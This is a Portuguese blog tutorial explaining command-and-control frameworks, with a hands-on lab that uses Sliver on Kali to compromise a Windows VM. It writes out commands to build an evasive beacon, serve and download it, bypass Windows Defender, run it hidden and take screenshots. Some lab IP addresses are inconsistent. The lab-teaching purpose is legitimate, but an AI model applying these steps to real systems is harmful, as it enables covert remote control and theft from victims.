---
title: "C2 na prática: como hackers controlam centenas de máquinas de uma vez (+ hackeando um Windows)"
description: "Como frameworks de C2, como o Sliver, controlam centenas de máquinas comprometidas com beacons e listeners. Laboratório prático com Kali e Windows."
date: 2026-12-29T00:36:16-03:00
slug: "c2-na-pratica-laboratorio-com-sliver"
translationKey: "c2-sliver"
image: "/p/c2-na-pratica-laboratorio-com-sliver/c2-capa.png"
categories:
    - "Segurança"
tags:
    - "c2"
    - "sliver"
    - "red-team"
    - "pentesting"
    - "hacking"
draft: false
---
Depois que um hacker consegue invadir uma máquina (seja por phishing, exploração de vulnerabilidade, senha vazada ou qualquer outro vetor), ele precisa de um mecanismo para continuar controlando esse equipamento comprometido.

Pensando em operações de larga escala, onde centenas ou milhares de máquinas podem ser comprometidas, os invasores precisam de uma forma de gerenciar todas elas de maneira eficiente. É aí que entram os frameworks de **C2 (Command and Control)**.

## O que é um C2?

C2 (ou C&C) é o conjunto de infraestrutura e protocolo que um atacante usa para se comunicar com as máquinas comprometidas depois de um ataque bem-sucedido. Ele tem três peças principais:

- **Implant (ou agente):** o programa que roda na máquina comprometida. É ele que recebe os comandos e devolve o resultado.
- **Listener:** o serviço que fica esperando os implants se conectarem (geralmente escutando em HTTP(S), DNS ou outro protocolo comum, justamente para não chamar atenção no tráfego de rede).
- **Servidor C2 / operador:** a aplicação que o atacante usa para gerenciar os implants: enviar comandos, listar sessões ativas, gerar novos implants, etc. É o “painel de controle” do ataque.

### Frameworks utilizados no crime

Existem dezenas de frameworks de C2, mas o mercado criminoso se consolidou em torno de poucos nomes:

- **Cobalt Strike:** o veterano comercial, feito pela Fortra. Continua sendo o mais usado em intrusões reais, já que builds crackeadas circulam há anos e os atacantes conhecem a ferramenta a fundo.
- **Sliver:** open source (GPLv3), escrito em Go e mantido pela Bishop Fox. É o “Cobalt Strike de graça”, com suporte a mTLS, HTTP(S), DNS e WireGuard, e é usado tanto por APTs quanto por grupos de ransomware.
- **Mythic:** também open source, com arquitetura modular, em que cada tipo de agente é um “container” plugável.
- **Havoc:** também open source, citado entre os frameworks mais usados por APTs.
- **Brute Ratel:** desenhado para escapar de EDR e com licenciamento fechado, mas suas versões crackeadas dominam o circuito criminoso.

Para este artigo escolhi o Sliver por ser um framework open source bem completo e que é utilizado em ataques reais.

![Página do site do framework Sliver](/p/c2-na-pratica-laboratorio-com-sliver/sliver-site.png)\
*Site do framework Sliver*

### Beacon vs. sessão interativa

Frameworks modernos de C2 (Sliver, Cobalt Strike, Mythic, entre outros) normalmente oferecem dois modos de implant:

- **Sessão interativa:** o implant mantém uma conexão praticamente constante com o servidor. É rápido para o atacante operar, mas gera tráfego de rede mais visível e constante.
- **Beacon:** o implant “acorda” de tempos em tempos (por exemplo, a cada 60 segundos, ou com variação aleatória, o *jitter*), pergunta ao servidor “tem algum comando pra mim?”, executa se tiver, e volta a dormir.

O modo beacon é o preferido em operações reais porque gera muito menos tráfego, o que dificulta a detecção por ferramentas de rede. Além disso, funciona bem em redes com saída restrita, já que é o implant quem inicia a conexão (outbound), e não o contrário. Por fim, permite que o atacante gerencie um número muito maior de máquinas sem precisar manter conexões abertas o tempo todo.

### Como atacantes escalam isso para centenas de máquinas

Ataques a alvos específicos normalmente envolvem apenas uma ou algumas máquinas comprometidas. Mas quando o objetivo é atingir um grande número de vítimas, a operação precisa ser escalável.

![Diagrama de exemplo de uma botnet](/p/c2-na-pratica-laboratorio-com-sliver/diagrama-botnet.png)\
*Diagrama de exemplo de uma botnet*

Pensando nas famosas botnets, onde centenas ou milhares de máquinas são controladas remotamente, o atacante precisa de uma infraestrutura que suporte esse volume e que seja difícil de derrubar.

O problema de escala aparece em duas frentes. A primeira é como colocar o implant em centenas de máquinas sem precisar de um humano operando cada uma. A segunda é como fazer todas essas máquinas encontrarem o servidor de C2 sem que o servidor vire um ponto único de falha (se ele cair, ou for descoberto e bloqueado, toda a operação morre de uma vez).

Um framework de C2 resolve esses dois problemas por meio de duas estratégias: a forma como o implant é distribuído e a forma como a infraestrutura de C2 é construída para aguentar escala e se esconder.

### Distribuição do implant

Como o objetivo é atingir o maior número de máquinas possível, o atacante precisa de um vetor de distribuição que seja eficiente e de baixa intervenção humana. Alguns exemplos comuns são:

- **Phishing:** e-mails que levam a vítima a clicar em um link malicioso ou a abrir um anexo. É de longe o vetor mais comum, porque explora a pessoa, não o software.
- **Documentos e arquivos infectados:** planilhas e documentos do Office com macros maliciosas, PDFs com scripts embutidos, ou instaladores de software “crackeado” que escondem o implant junto com o programa esperado.
- **Comprometimento de cadeia de suprimentos (supply chain):** quando o atacante compromete um software ou atualização legítima, distribuindo o implant para todo mundo que confia naquele fornecedor.
- **Exploração direta:** quando o atacante já tem acesso a uma máquina (por uma vulnerabilidade, por exemplo) e usa esse acesso para espalhar o implant lateralmente para outras máquinas da mesma rede.

![Animação ilustrando a distribuição do implant](/p/c2-na-pratica-laboratorio-com-sliver/distribuicao-implant.gif)

Em qualquer um desses casos, o resultado é o mesmo: um número grande de máquinas diferentes, com o mesmo implant instalado, todas configuradas para falar com o mesmo (ou os mesmos) servidor de C2.

### Infraestrutura redundante e discreta

Com centenas de implants reportando, o atacante precisa de uma infraestrutura que não dependa de um único servidor exposto diretamente, seja por resiliência (se um servidor cair ou for bloqueado, a operação continua) ou por evasão (esconder onde está o servidor “de verdade”).

Para isso, é comum usar:

- **Redirectors:** servidores intermediários (muitas vezes baratos e descartáveis) que só repassam o tráfego dos implants para o servidor C2 real, sem guardar nenhuma lógica da operação. Se um redirector for descoberto e bloqueado pelo time de defesa, o atacante perde um servidor “de fachada”, mas o servidor C2 principal continua escondido.
- **Domain fronting / uso de CDNs e nuvens confiáveis:** rotear o tráfego através de serviços legítimos (nuvens públicas, CDNs) para que o tráfego do implant pareça tráfego comum a um serviço confiável, dificultando o bloqueio por IP ou domínio.
- **Rotação de domínios e IPs:** trocar periodicamente os endereços que os implants usam para se conectar, para que um bloqueio não derrube toda a operação de uma vez.
- **Perfis de C2 (malleable profiles):** configurar o tráfego do implant para imitar protocolos legítimos (como se fosse uma atualização do Windows, ou tráfego comum de um site qualquer), dificultando a detecção por assinatura.

A arquitetura comum é essa: vetores de distribuição em massa e uma infraestrutura resiliente, muitas vezes hospedada em **bulletproof hosting** (provedores que ignoram abusos e reclamações, permitindo que criminosos mantenham o C2 no ar sem risco de derrubada por pedidos legais).

![Gato se escondendo](/p/c2-na-pratica-laboratorio-com-sliver/gato-escondendo.gif)\
*Gato se escondendo*

## Na prática: montando um servidor C2 e atacando um alvo

Para mostrar na prática como esse tipo de operação costuma funcionar, montei um laboratório controlado para ver como esse tipo de framework funciona.

### Topologia do laboratório

Para esse laboratório, usei o meu servidor Proxmox para criar duas máquinas virtuais na mesma rede interna *192.168.1.0/24*:

- **100 (windows)**: a máquina “vítima”, onde o implant vai ser executado. IP *192.168.1.100*.
- **101 (kali)**: o servidor e o operador do Sliver. IP *192.168.1.101*.

Diferente das operações reais, aqui é tudo bem simples: ambas as máquinas na mesma rede, sem redirectors, sem antivírus, sem firewall e sem nenhuma camada de evasão. O objetivo é ver o mecanismo cru, sem ruído.

![As duas VMs no Proxmox](/p/c2-na-pratica-laboratorio-com-sliver/proxmox-vms.png)\
**As duas VMs no Proxmox: 100 (Windows vítima), 101 (Kali, servidor/operador)**

### 1. Instalando o Sliver no Kali

A instalação oficial é um one-liner:

```bash
curl https://sliver.sh/install | sudo bash
```

O script baixa o binário mais recente, instala o *sliver-server* e o *sliver-client* em */usr/local/bin* e configura o serviço. Depois é só checar a versão:

```bash
sliver version
```

E subir o servidor:

```bash
sliver
```

No primeiro boot ele gera as chaves do servidor e abre o console interativo. A partir daí todos os comandos são digitados dentro do prompt *sliver >*.

![Console do Sliver no Kali](/p/c2-na-pratica-laboratorio-com-sliver/sliver-console.png)

### 2. Configurando o listener

Como as duas VMs estão na mesma rede e não há nada no meio do caminho, usei **mTLS** (o transporte mais direto do Sliver, em que cliente e servidor trocam certificados e o canal fica cifrado dos dois lados). É menos “realista” que HTTP(S) atrás de um CDN, mas é o mais simples de enxergar no laboratório.

```bash
sliver > mtls - lhost 0.0.0.0 - lport 8888
```

O *0.0.0.0* faz o listener aceitar conexões em qualquer interface da VM Kali, e a porta 8888 é o padrão do Sliver para mTLS (ou seja, é justamente o tipo de configuração “de fábrica” que costuma aparecer em relatórios de threat intel). Para conferir se subiu:

```bash
sliver > jobs
```

![Listener mTLS rodando como job](/p/c2-na-pratica-laboratorio-com-sliver/listener-mtls-jobs.png)\
*job rodando*

### 3. Gerando o implant (beacon) para Windows

Aqui é onde o modo beacon entra. O comando completo que usei:

```bash
sliver > generate beacon --mtls 192.168.30.183:8888 \
  --os windows --arch amd64 \
  --seconds 60 --jitter 40 \
  --skip-symbols \
  --name lab-beacon \
  --save /home/kali/implants/
```

O que cada flag faz:

- *beacon*: gera um implant que faz check-in periódico, em vez de sessão interativa.
- *--mtls 192.168.30.183:8888*: aponta o implant para o listener que subimos no passo anterior, o IP do Kali, não o localhost, senão o Windows não acha.
- *--os windows --arch amd64*: compila para Windows 64 bits.
- *--seconds 60*: o beacon “acorda” a cada 60 segundos.
- *--jitter 40*: adiciona até 40% de variação aleatória nesse intervalo. É o que quebra o padrão exato de “de minuto em minuto” que denuncia beaconing.
- *--skip-symbols*: remove a tabela de símbolos do binário, deixando o executável menor e um pouco menos legível para quem faz engenharia reversa.
- *--name lab-beacon*: nome que o Sliver dá ao arquivo/implant gerado.
- *--save*: diretório onde o binário é salvo.

A geração não é instantânea: o Sliver compila o Go e ofusca os símbolos, o que leva algum tempo. Ao terminar, ele imprime o caminho do arquivo gerado. Conferindo no shell:

```bash
file /home/kali/implants/lab-beacon.exe
```

![Beacon gerado pelo Sliver](/p/c2-na-pratica-laboratorio-com-sliver/beacon-gerado.png)\
*Beacon gerado*

![Arquivo .exe compilado PE32+](/p/c2-na-pratica-laboratorio-com-sliver/arquivo-pe32-exe.png)\
*Arquivo .exe compilado PE32+*

### 4. Implantando no Windows

Com o binário gerado, o passo mais fácil do laboratório: subir um servidor HTTP no Kali e baixar o arquivo na VM Windows.

No Kali:

```bash
cd /home/kali/implants/
python3 -m http.server 8000
```

![Servidor HTTP no Kali e Windows recém-instalado](/p/c2-na-pratica-laboratorio-com-sliver/servidor-http-kali.png)\
*Na esquerda, o Kali hospedando o malware; na direita, o Windows recém-instalado*

Na VM Windows, pelo PowerShell:

```powershell
Invoke-WebRequest -Uri http://192.168.30.183:8000/lab-beacon.exe -OutFile C:\Users\lab\lab-beacon.exe
```

![Download do implant no Windows](/p/c2-na-pratica-laboratorio-com-sliver/download-implant-windows.png)\
*Baixando o implant*

**O INESPERADO ACONTECEU!**
**O Windows Defender detectou o malware…**

Brincadeiras à parte, por mais básico que o Windows Defender seja, ele conseguiu detectar que tinha algo suspeito em nosso executável. Como criamos ele “cru”, sem nenhuma evasão, fica fácil para qualquer EDR identificá-lo.

![Windows Defender detectando o implant](/p/c2-na-pratica-laboratorio-com-sliver/defender-deteccao.png)

Bom, eu só marquei no Windows Defender que é para ele manter o arquivo. Vamos continuar.

![Permitindo o arquivo no Windows Defender](/p/c2-na-pratica-laboratorio-com-sliver/defender-permitir.gif)\
*Windows Defender depois que eu falei que estava tudo certo*

Depois é só executar. Para não ficar uma janela preta aberta na tela, o implant foi executado como processo em background (é um binário com subsistema GUI, então a janela nem sempre aparece, mas no laboratório deixei explícito):

```powershell
Start-Process C:\Users\lab\lab-beacon.exe -WindowStyle Hidden
```

E pronto. Nosso malware está rodando.

![lab-beacon.exe rodando](/p/c2-na-pratica-laboratorio-com-sliver/implant-rodando.png)\
*lab-beacon.exe rodando*

### 5. Sessão aberta: operando o beacon

De volta ao console do Sliver, agora no Kali: o beacon aparece na lista assim que faz o primeiro check-in. Como ele só fala com o servidor a cada ~60s (com jitter), pode levar até um minuto e meio para ele aparecer.

```bash
sliver > beacons
```

![Beacons ativos no Sliver](/p/c2-na-pratica-laboratorio-com-sliver/beacons-ativos.png)\
*Beacons ativos, olha nosso alvo aí.*

A coluna **Next Check-in** mostra quando ele vai falar de novo. Diferente de uma sessão, o beacon não é uma conexão persistente: cada comando que você digita entra numa fila e só é entregue quando o implant acorda e pergunta “tem algo pra mim?”.

Para selecionar o beacon e rodar comandos:

```bash
sliver > use e44c2298
```

Comandos básicos que testei dentro dele:

- *info* (informações da máquina: hostname, usuário, SO, arquitetura, processos. É o “quem eu sou” do implant).
- *getuid* (confirma o usuário no qual o beacon está rodando).
- *pwd* e *ls* (diretório atual e listagem de arquivos, igual a um shell).
- *screenshot* (tira um print da tela).

```text
[beacon] sliver > info
[beacon] sliver > getuid
[beacon] sliver > pwd
[beacon] sliver > ls
[beacon] sliver > screenshot
```

![Comandos executados no beacon](/p/c2-na-pratica-laboratorio-com-sliver/comandos-beacon.png)\
*Comandos executados.*

Repare numa coisa: os comandos foram transformados em tasks, porque o Sliver está esperando o próximo check-in do beacon.

Em modo sessão interativa o retorno seria imediato. É exatamente esse o custo do “low and slow”: você troca velocidade por discrição, e troca conexão persistente por check-ins espaçados. Numa operação com centenas de máquinas, é um preço que vale a pena.

![Tasks finalizadas](/p/c2-na-pratica-laboratorio-com-sliver/tasks-finalizadas.png)\
*Tasks finalizadas.*

![Screenshot tirado pelo implant](/p/c2-na-pratica-laboratorio-com-sliver/screenshot-implant.png)\
*Screenshot que nosso implant tirou.*

## Conclusão

Com esse laboratório simples, conseguimos ver na prática como funciona um framework de C2 moderno, e como ele permite que um atacante controle centenas de máquinas comprometidas de forma eficiente e discreta.

![Gato](/p/c2-na-pratica-laboratorio-com-sliver/gato.gif)\
*gato*

E por favor: NÃO implante nada em máquina que não seja sua.
